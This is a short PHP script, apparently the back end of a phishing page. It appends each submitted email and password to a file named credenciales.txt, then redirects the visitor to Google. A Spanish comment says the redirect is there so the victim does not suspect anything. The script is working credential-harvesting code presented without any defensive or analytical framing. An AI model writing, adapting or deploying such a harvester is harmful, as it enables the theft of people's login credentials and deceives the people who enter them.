<?php
$datos = $_POST['email'] . ":" . $_POST['password'];
$file = fopen("credenciales.txt", "a");
fwrite($file, $datos . "\n");
fclose($file);
// Redirige a Google para que no sospeche
header("Location: https://www.google.com");
exit();
?>
